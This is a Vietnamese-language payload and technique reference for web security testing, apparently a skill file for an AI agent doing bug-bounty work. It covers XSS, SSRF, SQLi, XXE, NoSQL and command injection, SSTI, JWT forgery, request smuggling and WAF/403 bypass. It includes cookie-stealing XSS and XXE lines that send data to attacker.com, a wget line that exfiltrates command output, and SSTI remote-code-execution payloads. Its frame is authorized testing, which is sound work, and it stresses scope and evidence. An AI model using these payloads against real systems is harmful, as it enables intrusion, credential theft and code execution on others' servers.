---
name: security-arsenal
description: "Tra cứu payload, cách kiểm tra bộ lọc, wordlist, mẫu gf và tiêu chí báo cáo cho XSS, SSRF, SQLi, XXE, NoSQLi, command injection, SSTI, IDOR, path traversal, HTTP smuggling, WebSocket và MFA. Dùng khi cần chọn ví dụ cụ thể hoặc phân biệt manh mối với finding đủ bằng chứng để gửi."
---

# Kho payload và kỹ thuật kiểm thử

Đây là tài liệu tra cứu: chọn đúng nhóm lỗi, hiểu dữ liệu đi tới đâu rồi dùng ví dụ phù hợp. **Payload** là đầu vào dùng để thử một giả thuyết. **Sink** là nơi đầu vào được dùng cho thao tác nhạy cảm, như dựng HTML, chạy lệnh, truy vấn dữ liệu hoặc tải URL. **OOB/OAST** là xác nhận qua kênh riêng, chẳng hạn callback về máy chủ đánh dấu của bạn.

Chỉ thực hiện các phép thử trong phạm vi được cho phép. Mẫu lệnh/payload được giữ theo bản gốc để không đổi cú pháp. Một phản hồi khác thường chưa tự chứng minh được lỗ hổng; cần đối chứng và tác động có thể tái hiện. Các nhận định về phiên bản, công cụ và mức nghiêm trọng thuộc bối cảnh nguồn gốc.

## Payload XSS

### Mẫu thăm dò cơ bản

```javascript
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
"><script>alert(1)</script>
'><img src=x onerror=alert(1)>
javascript:alert(document.domain)
```

### Minh họa lấy cookie để chứng minh tác động

```javascript
<script>document.location='https://attacker.com/c?c='+document.cookie</script>
<img src=x onerror="fetch('https://attacker.com?c='+document.cookie)">
<script>fetch('https://attacker.com?c='+btoa(document.cookie))</script>
```

### Kiểm tra khả năng vượt CSP

Kết quả phụ thuộc policy thực tế và ngữ cảnh chèn. Không phải mẫu nào dưới đây cũng chạy khi CSP đang chặn inline script.

```javascript
// Nếu inline script bị CSP chặn, cần theo khả năng fetch/XHR và ranh giới dữ liệu thực tế.
<img src=x onerror="fetch('https://attacker.com?d='+btoa(document.cookie))">

// Nếu script-src dùng nonce, xem nonce có bị đưa vào ngữ cảnh cho phép đầu vào ngoài thực thi không.
<script nonce="NONCE_FROM_PAGE">alert(1)</script>

// Angular template injection cần xét phiên bản và chính sách CSP.
{{constructor.constructor('alert(1)')()}}

// Dữ liệu tới dangerouslySetInnerHTML của React.
// Dữ liệu gắn v-html của Vue.

// mXSS: cấu trúc HTML thay đổi sau parser/sanitizer dẫn tới ngữ cảnh thực thi.
<noscript><p title="</noscript><img src=x onerror=alert(1)>">

// Payload nhiều ngữ cảnh HTML/JS/CSS; cần thử đúng vị trí chèn.
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><script>prompt(1)</script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><script>alert(1)</script>
```

### Nguồn đầu vào và nơi xử lý nguy hiểm của DOM XSS

Theo dõi toàn bộ đường đi từ source tới sink; chỉ thấy `location.hash` hoặc `innerHTML` riêng lẻ chưa đủ kết luận.

```javascript
// Nguồn dữ liệu người dùng kiểm soát.
location.hash
location.search
location.href
document.referrer
window.name
document.URL

// Sink xử lý dữ liệu nhạy cảm hoặc chạy mã.
innerHTML = SOURCE
outerHTML = SOURCE
document.write(SOURCE)
eval(SOURCE)
setTimeout(SOURCE, ...)   // Dạng đối số là chuỗi.
setInterval(SOURCE, ...)
new Function(SOURCE)
element.src = SOURCE      // URI javascript: trong ngữ cảnh điều hướng.
element.href = SOURCE
location.href = SOURCE
```

## Payload SSRF

### Metadata cloud

```bash
# Ví dụ AWS.
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/dynamic/instance-identity/document

# Ví dụ GCP.
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# Header yêu cầu: Metadata-Flavor: Google.

# Ví dụ Azure IMDS.
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Header yêu cầu: Metadata: true.
```

### Nhận diện dịch vụ nội bộ

```bash
http://localhost:6379      # Redis chưa xác thực, giao thức RESP.
http://localhost:9200      # Elasticsearch, ví dụ endpoint /_cat/indices.
http://localhost:27017     # MongoDB dùng giao thức binary; lỗi kết nối/timeout chỉ là tín hiệu cần phân biệt.
http://localhost:8080      # Trang quản trị.
http://localhost:2375      # Docker API, ví dụ GET /containers/json.
http://localhost:10.96.0.1:443  # API server Kubernetes.
```

### Cách viết IP khác nhau để kiểm tra bộ lọc

```bash
# Các cách biểu diễn loopback 127.0.0.1 trong ví dụ; parser thực tế có thể chặn một số dạng.
http://2130706433          # Biểu diễn số thập phân.
http://0177.0.0.1          # Biểu diễn bát phân.
http://0x7f.0x0.0x0.0x1   # Biểu diễn thập lục phân.
http://127.1               # Dạng địa chỉ rút gọn.
http://[::1]               # Loopback IPv6.
http://[::ffff:127.0.0.1]  # IPv4 ánh xạ trong IPv6.
http://[::ffff:0x7f000001] # IPv6 pha cách biểu diễn hex.

# DNS rebinding: tên phân giải ra ngoài khi kiểm allowlist rồi đổi vào nội bộ lúc kết nối; cần xác minh thời điểm resolve.

# Chuỗi redirect, theo mẫu nền tảng ở nguồn:
# Nếu bộ lọc chỉ kiểm URL đầu nhưng HTTP client tự theo redirect:
http://allowed-domain.com/redirect?to=http://169.254.169.254/
```

## Mẫu đầu vào kiểm thử chèn lệnh SQL (SQL injection)

### Dấu hiệu ban đầu

```sql
'
''
`
')
'))
' OR '1'='1
' OR 1=1--
' OR 1=1#
' UNION SELECT NULL--
'; WAITFOR DELAY '0:0:5'--   -- MSSQL time-based
'; SELECT SLEEP(5)--          -- MySQL time-based
' OR SLEEP(5)--
```

### UNION: xác định số cột

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--
```

### Nhận diện hệ quản trị và chứng minh đọc được dữ liệu

```sql
-- Chọn giả thuyết DBMS từ stack rồi xác minh: ASP/IIS thường gợi MSSQL, PHP gợi MySQL, Java/Python có thể PG/Oracle; không coi là quy tắc chắc chắn.
-- Đếm cột bằng biến thể ORDER BY trong mẫu SQLi, đối chiếu lỗi từng bước.
0' UNION SELECT NULL,'MARKER',NULL--               -- find a displayable column
-- Nhận diện DB/danh tính bằng lượng dữ liệu tối thiểu cần để chứng minh.
0' UNION SELECT NULL,@@version,NULL--              -- MSSQL/MySQL
0' UNION SELECT NULL,version(),NULL--              -- PostgreSQL
0' UNION SELECT NULL,SYSTEM_USER,NULL--            -- MSSQL (current_user / USER() elsewhere)
-- Đọc schema và chọn một giá trị phù hợp, không thu cả bảng nhạy cảm nếu không cần.
0' UNION SELECT NULL,TABLE_NAME,NULL FROM INFORMATION_SCHEMA.TABLES--   -- MySQL/MSSQL/PG (Oracle: ALL_TABLES)
-- Các hàm gom chuỗi trong ví dụ: GROUP_CONCAT, STRING_AGG và LISTAGG.
```

Đọc trái phép dữ liệu cấu hình/thông tin xác thực là tác động độc lập có thể báo cáo; hãy dựa vào dữ liệu chứng minh được, thay vì chỉ HTTP 500. Chỉ xem xét nâng từ quyền DB sang hệ điều hành nếu tài khoản DB có quyền sysadmin/superuser **và** thực thi trên host nằm trong phạm vi cho phép.

### Blind SQLi: xác nhận qua thời gian

```sql
# Ví dụ MySQL.
' AND SLEEP(5)--
# Ví dụ PostgreSQL.
' AND pg_sleep(5)--
# Ví dụ MSSQL.
'; WAITFOR DELAY '0:0:5'--
# Ví dụ Oracle Database.
' AND 1=dbms_pipe.receive_message('a',5)--
```

### Biến thể kiểm tra WAF

```sql
/*!50000 SELECT*/ * FROM users     -- Comment thực thi theo phiên bản MySQL
SE/**/LECT * FROM users             -- Chèn comment vào giữa từ khóa
SeLeCt * FrOm uSeRs                -- case variation
%27 OR %271%27=%271                 -- URL encoding
ʼ OR ʼ1ʼ=ʼ1                       -- Unicode apostrophe
```

## Payload XXE

### Đọc tệp bằng external entity

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>
```

### Blind: gọi HTTP ra ngoài và quan sát DNS/callback

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.burpcollaborator.net/xxe">]>
<foo>&xxe;</foo>
```

### Blind: kênh DNS và dữ liệu đưa ra ngoài

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % data SYSTEM "file:///etc/passwd">
  <!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://attacker.com/?%data;'>">
  %param1;
]>
<foo>&exfil;</foo>
```

### Qua tệp DOCX/SVG/PDF được tải lên

SVG có thể chứa `<image href="file:///etc/passwd" />`; DOCX có XML ở `word/document.xml`. Kiểm tra bộ xử lý phía máy chủ có đọc entity/tài nguyên ngoài hay không, thay vì chỉ kiểm tra trình duyệt mở tệp.

## Mẫu đầu vào kiểm thử duyệt vượt thư mục

```bash
../../../etc/passwd
....//....//....//etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd   # URL-encode hai lần.
/etc/passwd%00.jpg                     # Cắt chuỗi ở byte NUL nếu parser có hành vi đó.
....\/....\/etc/passwd                 # Kết hợp các dấu phân cách.
```

## IDOR và vượt kiểm tra quyền

### Theo chiều ngang: chạm dữ liệu của tài khoản cùng cấp

```bash
# Đổi ID dạng số để đối chiếu quyền.
GET /api/user/123/profile → GET /api/user/124/profile

# Đổi UUID hợp lệ của tài khoản thử B để đối chiếu quyền.
GET /api/profile/a1b2c3d4-... → GET /api/profile/e5f6g7h8-...

# Đổi HTTP method.
PUT /api/user/123 (protected) → DELETE /api/user/123 (not protected)

# Đối chiếu API phiên bản cũ.
GET /v2/users/123 (protected) → GET /v1/users/123 (not protected)

# Thêm tham số.
GET /api/orders → GET /api/orders?user_id=456
```

### Theo chiều dọc: đạt thao tác/quyền cao hơn

```bash
# Tham số trùng tên/khác giá trị.
POST /api/user/update
{"role": "admin"}
{"isAdmin": true}
{"admin": 1}

# Trường chưa hiện ở giao diện.
<input type="hidden" name="admin" value="true">
# Chỉnh request trong Burp trước khi gửi.

# Đọc schema GraphQL để tìm mutation quản trị rồi kiểm quyền gọi.
{"query": "{ __schema { types { name fields { name } } } }"}
```

## Vượt xác thực

### JWT

```bash
# Thử thuật toán none theo cách verifier xử lý.
# Giải mã phần JWT, đặt alg thành none rồi bỏ chữ ký để đối chiếu verifier.
import base64, json
header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip('=')
payload = base64.b64encode(json.dumps({"sub":"1","role":"admin"}).encode()).decode().rstrip('=')
token = f"{header}.{payload}."

# Dò secret theo wordlist trong môi trường được phép.
hashcat -a 0 -m 16500 jwt.txt ~/wordlists/rockyou.txt
```

> Nếu là cookie phiên mã hóa, ViewState hoặc blob xác thực **không phải JWT**: độ dài sau giải mã Base64 là bội của 8/16 và đổi một byte gây HTTP 500 có thể là manh mối CBC padding oracle. Đối chiếu mục **Padding oracle và dùng mật mã sai** trong `web2-vuln-classes` để hiểu phép thử PadBuster và chuỗi ViewState→RCE. Một lỗi 500 đơn lẻ chưa xác nhận oracle.

### OAuth

```bash
# Kiểm yêu cầu PKCE của luồng OAuth.
GET /oauth2/auth?response_type=code&client_id=X&redirect_uri=Y&scope=Z
# Thiếu code_challenge nhưng vẫn 302 là tín hiệu; phải kiểm cả bước đổi code và chính sách client.

# Đối chiếu tham số state.
GET /oauth2/auth?response_type=code&client_id=X&redirect_uri=Y&scope=Z
# State thiếu/tĩnh có thể ảnh hưởng CSRF hoặc liên kết tài khoản; phải chứng minh luồng tác động.
```

## Chèn truy vấn NoSQL trong MongoDB

### Đưa toán tử vào body JSON

```json
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}
{"username": "admin", "password": {"$gt": ""}}
{"$where": "this.username == 'admin'"}
{"username": {"$in": ["admin", "root", "administrator"]}}
```

### Tham số GET

```bash
# Chèn tham số URL để đối chiếu cách parser xử lý.
/login?username[$ne]=null&password[$ne]=null
/login?username[$regex]=.*&password[$regex]=.*
/login?username=admin&password[$gt]=

# Tham khảo toán tử MongoDB trong payload mẫu:
# $ne là khác; điều kiện khác null có thể khớp rộng tùy schema.
# $gt là lớn hơn; so với chuỗi rỗng có thể khớp nhiều giá trị tùy loại.
# $regex dùng biểu thức chính quy, ví dụ .* khớp rộng.
# $where nhận biểu thức JS khi được hỗ trợ/bật; khả năng chạy mã tùy phiên bản/cấu hình.
```

### Mẫu request kiểm tra đăng nhập

```bash
curl -s -X POST https://target.com/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'

# Dạng URL-encode cho tham số GET:
# username%5B%24ne%5D=null&password%5B%24ne%5D=null
```

## Command injection

### Nhận diện cơ bản

```bash
; id
| id
` id `
$(id)
&& id
|| id
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
```

### Không có đầu ra trực tiếp: xác nhận OOB

```bash
; curl https://attacker.burpcollaborator.net
; nslookup attacker.burpcollaborator.net
$(nslookup attacker.burpcollaborator.net)
`ping -c 1 attacker.burpcollaborator.net`
; wget https://attacker.com/$(id|base64)
```

### Biến thể khi ký tự bị lọc

```bash
# Biến thể khi bộ lọc chặn khoảng trắng.
;{cat,/etc/passwd}
;cat${IFS}/etc/passwd
;cat$IFS/etc/passwd
;IFS=,;cat,/etc/passwd

# Biến thể khi bộ lọc chặn từ khóa lệnh như cat hoặc id.
# Chèn dấu nháy để đối chiếu cách shell ghép từ.
;c'a't /etc/passwd
;c"a"t /etc/passwd
;$(printf '\x63\x61\x74') /etc/passwd

# Biến thể dùng giá trị môi trường trong môi trường thử.
;$BASH -c 'id'
;${IFS}id

# Ví dụ riêng cho Windows.
& dir
| type C:\Windows\win.ini
& ping -n 1 attacker.com
```

### Đầu vào nằm trong tên tệp

```bash
# Tên file upload làm điểm theo dữ liệu đầu vào.
test.jpg; id
test$(id).jpg
test`id`.jpg
../test.jpg
../../../../../../etc/passwd
```

## Chèn biểu thức phía máy chủ theo từng bộ máy template (SSTI)

### Mẫu phép tính để xác định cách xử lý

```
{{7*7}}        → 49 = Jinja2 (Python) or Twig (PHP)
${7*7}         → 49 = Freemarker (Java) or Spring EL
<%= 7*7 %>     → 49 = ERB (Ruby) or EJS (Node.js)
#{7*7}         → 49 = Mako (Python) or Pebble (Java)
*{7*7}         → 49 = Spring Thymeleaf
{{7*'7'}}      → 7777777 = Jinja2 (not Twig — Twig gives 49)
${"freemarker.template.utility.Execute"?new()("id")}  → Freemarker RCE
```

### Ví dụ thực thi theo engine

**Jinja2, Python/Flask/Django:**

```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}
```

**Twig, PHP/Symfony:**

```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
```

**FreeMarker, Java:**

```
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

**ERB, Ruby on Rails:**

```ruby
<%= `id` %>
<%= system("id") %>
<%= IO.popen('id').read %>
```

**Spring Thymeleaf:**

```java
${T(java.lang.Runtime).getRuntime().exec('id')}
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

**EJS, Node.js:**

```javascript
<%= process.mainModule.require('child_process').execSync('id') %>
```

### Tìm ở đâu

Trường tên/bio/username; template tiêu đề email; công cụ tạo hóa đơn/PDF; tham số đường dẫn được đưa lại vào trang; thông báo lỗi; kết quả tìm kiếm; HTTP header xuất hiện trong phản hồi dựng bằng template; template thông báo. Mấu chốt là đầu vào bị xử lý như template, không chỉ được hiển thị thành văn bản.

## Làm lệch cách phân tích yêu cầu HTTP (request smuggling)

Các ví dụ kiểm tra hai tầng proxy/backend hiểu ranh giới cùng request khác nhau. Timeout là dấu hiệu để điều tra, cần đối chứng trước khi kết luận desync và tác động.

### CL.TE: phía trước dùng Content-Length, phía sau dùng Transfer-Encoding

```http
POST / HTTP/1.1
Host: target.com
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

### TE.CL: phía trước dùng Transfer-Encoding, phía sau dùng Content-Length

```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 3

8
SMUGGLED
0


```

### TE.TE: làm một tầng bỏ qua Transfer-Encoding

```http
# Đổi cách viết Transfer-Encoding để đối chiếu hai tầng parser.
Transfer-Encoding: xchunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: x

Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
X: X[\n]Transfer-Encoding: chunked
Transfer-Encoding
: chunked
```

### H2.CL: HTTP/2 phía trước, chèn Content-Length

```
# Trong Burp Repeater chọn HTTP/2 cho phép thử tương ứng.
# Đối chiếu Content-Length tự đặt với cách frontend chuyển request.
# HTTP/2 phân tách body bằng frame nhưng vẫn có header Content-Length thông thường; không có pseudo-header :content-length chuẩn.
# Nếu backend dùng độ dài khác với frontend khi chuyển giao thức có thể gây lệch ranh giới request.
```

### Kiểm tra bằng Burp

Cài **HTTP Request Smuggler**, nhấp phải request → Extensions → HTTP Request Smuggler → Smuggle probe. Tiện ích gửi các dạng probe; bản gốc dùng timeout khoảng 10 giây ở CL.TE để nhận biết backend có thể đang chờ dữ liệu. Cần xác minh lặp lại và loại trừ chậm mạng/thời gian chờ thông thường.

### Tác động có thể nối tiếp

Desync có thể làm request sau bị ghép sai; nếu chứng minh được có thể lộ request/token, dùng nhầm quyền quản trị hoặc đầu độc cache để phát nội dung tới người khác. Đây là các hướng phải kiểm chứng đầy đủ, không phải tác động mặc định của mọi timeout.

## Tra cứu kiểm tra WAF

Phần này tổng hợp hướng thử từ báo cáo đã công bố, PortSwigger, PayloadsAllTheThings và nghiên cứu công khai. Các mẹo phụ thuộc phiên bản/cấu hình; tên sản phẩm không bảo đảm một kỹ thuật cụ thể sẽ hiệu quả.

### Nhận diện trang chặn trả HTTP 200

WAF có thể trả **200 OK nhưng body vẫn là trang chặn/challenge**:

- Cloudflare: body có `cf-challenge-form`.
- F5 BIG-IP: `The requested URL was rejected` và `Support ID: xxxx`.
- Imperva: CAPTCHA và `_Incapsula_Resource`.
- WAF nội bộ: `Your request has been blocked. Log ID: WAF-...`.
- AWS/CloudFront: trang lỗi tùy biến có thể trả 200 hoặc 403.

`poirot/tools/bypass_403.sh` dùng các nhãn:

| Kết luận công cụ | Ý nghĩa | Bước tiếp |
|---|---|---|
| `bypassed` | Status phù hợp, body khác mẫu chặn và không có dấu hiệu WAF đã biết | Kiểm tra quyền/nội dung thực sự tiếp cận được |
| `needs_review` | Status có vẻ được nhưng body chưa rõ | Xem thủ công |
| `blocked` | Khớp mẫu chặn hoặc độ dài gần mẫu chặn | Xem lại cách thử trong phạm vi cho phép |

Nguồn coi 401/500/502/503 là **tín hiệu có thể đã đi qua một lớp WAF**: 401 có thể từ middleware xác thực, 500 có thể là lỗi backend, 502/503 có thể liên quan upstream. Riêng status không chứng minh đã chạm origin hoặc đã có lỗ hổng.

Script lấy một mẫu phản hồi chặn bằng payload XSS `/?_waftest=<script>...` rồi so các probe. Điều kiện phân loại của nguồn là: status trong `{200, 201, 204, 301, 302, 401, 500, 502, 503}`, body không khớp chữ ký chặn, và độ dài lệch hơn 5% so với mẫu. Đây là heuristic của công cụ, cần đọc body và tái hiện thao tác để kết luận.

### Giữ ID log của WAF

| WAF | Nơi lấy ID | Cách dùng theo nguồn |
|---|---|---|
| Cloudflare | `CF-Ray: 8a3b...-NRT` | Mã PoP gợi ý điểm hiện diện xử lý request, không mặc nhiên là vị trí origin |
| F5 BIG-IP | Body `Support ID: 1234567890123456789` | Tra cứu sự kiện; nguồn còn gợi ý xem phần đầu có liên quan thời gian |
| ModSecurity | Body `[id "942100"]` | ID của quy tắc đã kích hoạt |
| Imperva | Body `incident ID: 12345-6789` | Ghép với log; nguồn gợi ý xem chênh số thứ tự |
| AWS | `X-Amzn-Trace-Id: Root=1-<hex-ts>-...` | Thành phần thời gian dạng hex và ID truy vết |
| WAF khác | `Log ID: WAF-20240512-xxxx` | Đưa vào báo cáo để bên sàng lọc tra log nội bộ |

`poirot/tools/bypass_403.sh` và `poirot/tools/waf_response_analyzer.py --classify` có phần trích ID. ID giúp đối chiếu request với log, không phải bằng chứng độc lập của lỗi.

### Bảng biến thể cho phản hồi 403

| Nhóm | Cách thử | Ví dụ giữ theo nguồn |
|---|---|---|
| Header IP | X-Forwarded-For | `X-Forwarded-For: 127.0.0.1` |
| Header IP | True-Client-IP | `True-Client-IP: 127.0.0.1` |
| Header IP | CF-Connecting-IP | `CF-Connecting-IP: 127.0.0.1` |
| Header IP | X-Originating-IP | `X-Originating-IP: 127.0.0.1` |
| Header IP | X-ProxyUser-Ip | `X-ProxyUser-Ip: 127.0.0.1` |
| Header IP | Client-IP | `Client-IP: 127.0.0.1` |
| Header IP | Forwarded, RFC 7239 | `Forwarded: for=127.0.0.1` |
| Header IP | X-Remote-Addr | `X-Remote-Addr: 127.0.0.1` |
| Header IP | X-Remote-IP | `X-Remote-IP: 127.0.0.1` |
| Header IP | Via | `Via: 1.1 127.0.0.1` |
| Viết lại URL | X-Original-URL | `X-Original-URL: /admin` |
| Viết lại URL | X-Rewrite-URL | `X-Rewrite-URL: /admin` |
| Viết lại URL | X-Forwarded-Host | `X-Forwarded-Host: localhost` |
| Viết lại URL | X-Custom-IP-Authorization | `X-Custom-IP-Authorization: 127.0.0.1` |
| Ghi đè method | X-HTTP-Method-Override | `X-HTTP-Method-Override: GET` |
| Đổi method | POST/PUT/TRACE | `POST /admin`, `PUT /admin`, `TRACE /admin` |
| Mã hóa đường dẫn | URL một lần | `/admin/%2e/`, `/admin%2F` |
| Mã hóa đường dẫn | URL hai lần | `/admin/%252e/`, `/admin%252F` |
| Mã hóa đường dẫn | Unicode overlong | `/admin/%c0%2e/`, `/admin/%c0%af/` |
| Biến thể đường dẫn | Dấu chấm phẩy | `/admin;/`, `/admin/.;/` |
| Biến thể đường dẫn | Hai chấm và chấm phẩy | `/admin/..;/`, `/admin..;/` |
| Biến thể đường dẫn | Dấu chấm/gạch chéo cuối | `/admin/.`, `/admin//`, `/.admin` |
| Biến thể đường dẫn | Khoảng trắng/tab/xuống dòng mã hóa | `/admin%20`, `/admin%09`, `/admin%0a` |
| Biến thể đường dẫn | Hậu tố | `/admin.json`, `/admin.html`, `/admin.css`, `/admin#` |

### Dấu hiệu nhận diện WAF

| Sản phẩm | Dấu hiệu của nguồn |
|---|---|
| Cloudflare | Header `cf-ray:`, cookie `__cfduid`/`__cf_bm`, trang `Attention Required` |
| AWS WAF | 403 và header `x-amzn-requestid:`, `x-amzn-trace-id:`, `x-amz-cf-id:` |
| Akamai | Header `akamai-x-*`, trang `Access Denied` kèm số tham chiếu |
| Imperva/Incapsula | Cookie `incap_ses_*`/`visid_incap_*`, `X-CDN: Imperva` |
| ModSecurity | `mod_security` hoặc `NAXSI` trong body 4xx |
| F5 BIG-IP ASM | Cookie kiểu `TS01abcdef`, header `F5-TrafficShield` |
| Barracuda | Cookie `barra_counter_session` |
| Wordfence | Trang chặn có `Generated by Wordfence` |
| Sucuri | Header `X-Sucuri-ID` |

### Hướng thử theo sản phẩm trong bản gốc

| WAF | Biến thể | Giả thuyết khác biệt cần kiểm tra |
|---|---|---|
| Cloudflare | `Transfer-Encoding: chunked` + `X-Forwarded-Host: localhost` | Các tầng phân tích header khác nhau |
| Cloudflare | Kết nối trực tiếp IP origin | Origin có bị bảo vệ tương đương không; IP phải được phép kiểm tra |
| AWS WAF | `UN/**/ION SE/**/LECT` | Quy tắc và DB chia token khác nhau |
| AWS WAF | Body lớn hơn 8 KB | Giới hạn kiểm tra body phụ thuộc dịch vụ/cấu hình; nguồn mô tả trường hợp bỏ qua phần vượt ngưỡng |
| Imperva | `%c0%2e%c0%2e/admin` | Cách giải mã khác backend |
| Imperva | `?id=1&id=2 UNION SELECT` | Một tầng đọc giá trị đầu, tầng khác đọc giá trị cuối |
| F5 BIG-IP | `//admin` | Chuẩn hóa đường dẫn khác nhau |
| ModSecurity | Nhiều lớp URL/HTML/Unicode | Chuỗi biến đổi được giải mã ở các bước khác nhau |
| Akamai | `Pragma: akamai-x-cache-on` | Hành vi debug/cache; nguồn gợi ý kiểm tra đường không qua cache |

### Mã hóa đầu vào

| Kiểu | Chuỗi gốc | Biến thể nguồn nêu | Ngữ cảnh |
|---|---|---|---|
| URL một lần | `'` | `%27` | URL |
| URL hai lần | `'` | `%2527` | Nhiều bước giải mã |
| URL nhiều lớp | `'` | `%25252527` | Chuỗi proxy; nguồn gọi ba lớp, giữ nguyên chuỗi để đối chiếu |
| Unicode JS | `'` | `'` | Dòng gốc không thể hiện khác biệt rõ |
| HTML thập phân | `'` | `&#39;` | HTML |
| HTML hex | `'` | `&#x27;` | HTML |
| Chú thích SQL | `SELECT` | `SE/**/LECT` | Bộ phân tích SQL |
| Comment phiên bản MySQL | `SELECT` | `/*!50000 SELECT*/` | MySQL |
| Khoảng trắng SQL | Dấu cách | `/**/`, `%0a`, `%0b`, `+` | Kiểm tra cách tách token |
| Toán tử SQL | `OR` | `\|\|` | Phụ thuộc hệ DB/chế độ SQL |
| Toán tử SQL | `=` | `LIKE` | Đối chiếu ý nghĩa phép so sánh |
| Base64 XSS | `alert(1)` | `<svg onload=eval(atob('YWxlcnQoMSk='))>` | Bộ lọc từ khóa |

Lệnh tạo biến thể: `poirot/tools/waf_encoder.py "<payload>" --class sqli|xss|generic`. Trong cách ghi này, `sqli|xss|generic` biểu thị các lựa chọn của option, không phải lệnh pipe để nhập nguyên văn.

### Hai tầng hiểu Content-Type khác nhau

| Biến thể | Điều cần quan sát |
|---|---|
| Hai header Content-Type | Backend chọn một giá trị, WAF chọn giá trị khác |
| `application/json` cho dữ liệu form | Hai nhóm quy tắc/parser có khác nhau không |
| `text/plain` chứa JSON | WAF có bỏ kiểm tra trong khi ứng dụng vẫn đọc JSON không |
| `charset=utf-16le` trong một part | Backend giải mã được còn WAF thấy byte null xen kẽ |
| `boundary=x; BOUNDARY=y` | Khác biệt xử lý trùng tên/hoa thường |

### Hai tầng hiểu multipart khác nhau

| Biến thể | Điều cần quan sát |
|---|---|
| Boundary đơn giản `boundary=x` | Quy tắc chỉ nhận mẫu boundary quen thuộc có bỏ sót không |
| Null byte `--x\x00` | Một parser cắt ở null, parser kia đọc tiếp |
| `Content-Disposition: form-data; name="f"; x=filename="shell.aspx"` | Một tầng hiểu filename trong tham số phụ |
| Thêm part sau `--x--` | Một tầng dừng, tầng khác xử lý phần dư |
| `Content-Type: image/jpeg` cho một part | Bộ quét có tin loại khai báo mà bỏ nội dung không |
| Lặp `filename=` | Hai tầng chọn giá trị khác nhau |
| Trộn CRLF/LF | Parser chặt và parser dễ dãi nhận ranh giới khác nhau |

Tạo biến thể bằng `poirot/tools/multipart_mutator.py --file shell.aspx --field file`.

### Tìm origin phía sau Cloudflare

```bash
# Certificate transparency có thể lưu dấu IP/domain origin trước WAF.
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" | jq -r '.[].name_value' | sort -u

# Tìm Shodan theo thuộc tính certificate được phép tra.
shodan search "ssl.cert.subject.cn:$TARGET"

# Dữ liệu DNS lịch sử.
curl -s "https://viewdns.info/iphistory/?domain=$TARGET"

# Truy cập origin trực tiếp nếu tài sản/hoạt động đó thuộc scope.
curl --resolve "$TARGET:443:<origin-ip>" "https://$TARGET/admin"
```

### Trình tự xử lý một phản hồi 403

1. Chạy `/bypass-403 <url>`. Nguồn ghi 17 header + 15 đường dẫn + 6 method = 38 probe. Nếu có tín hiệu, xác nhận endpoint thật và quyền tiếp cận được.
2. Nhận diện WAF từ đầu ra hoặc wafw00f; chọn hướng thử trong bảng sản phẩm thay vì thử mọi biến thể tùy ý.
3. Nếu payload bị chặn, tạo biến thể bằng `poirot/tools/waf_encoder.py "<payload>" --class sqli|xss`. Xem body và đối chứng, không dừng ở một HTTP 200.
4. Nếu là upload, dùng `poirot/tools/multipart_mutator.py --file shell --field f`; nguồn nêu 10 biến thể parser.
5. Nếu sau khoảng 5 phút vẫn không có tín hiệu tiến triển, ghi lại rồi chuyển giả thuyết khác theo quy tắc thời gian của tài liệu.

### Ký tự xen giữa làm parser tách token khác nhau

Một parser có thể bỏ qua ký tự mà bộ lọc lại dùng để tách token. Cần kiểm tra trên đúng ngữ cảnh; các mẫu không có hiệu lực phổ quát.

```
<script>+-+-1-+-+alert(1)+-+-</script>
<BODY onload!#$%&()*~+-_.,:;?@[/|\]^`=alert(1)>
/?id=1+un/**/ion+sel/**/ect+1,2--
```

### Unicode được chuẩn hóa sau bước kiểm tra WAF

Một số ký tự full-width U+FF01–U+FF5E được NFKD chuyển về ASCII. Nguồn còn gợi ý chữ số Ba Tư/Ả Rập `۰–۹`. Cần quan sát server thực sự chuẩn hóa ký tự nào, ở bước nào; không suy rằng mọi ký tự nhìn giống nhau đều tương đương.

```html
＜img src⁼p onerror⁼＇prompt⁽1⁾＇﹥
<!-- Ví dụ chuẩn hóa NFKD có thể biến ký tự sang cấu trúc HTML khác; cần đối chiếu parser thực. -->

<marquee onstart=pr۰mpt()>
<!-- ۰ = Persian digit zero = 'o' under some normalizers -->
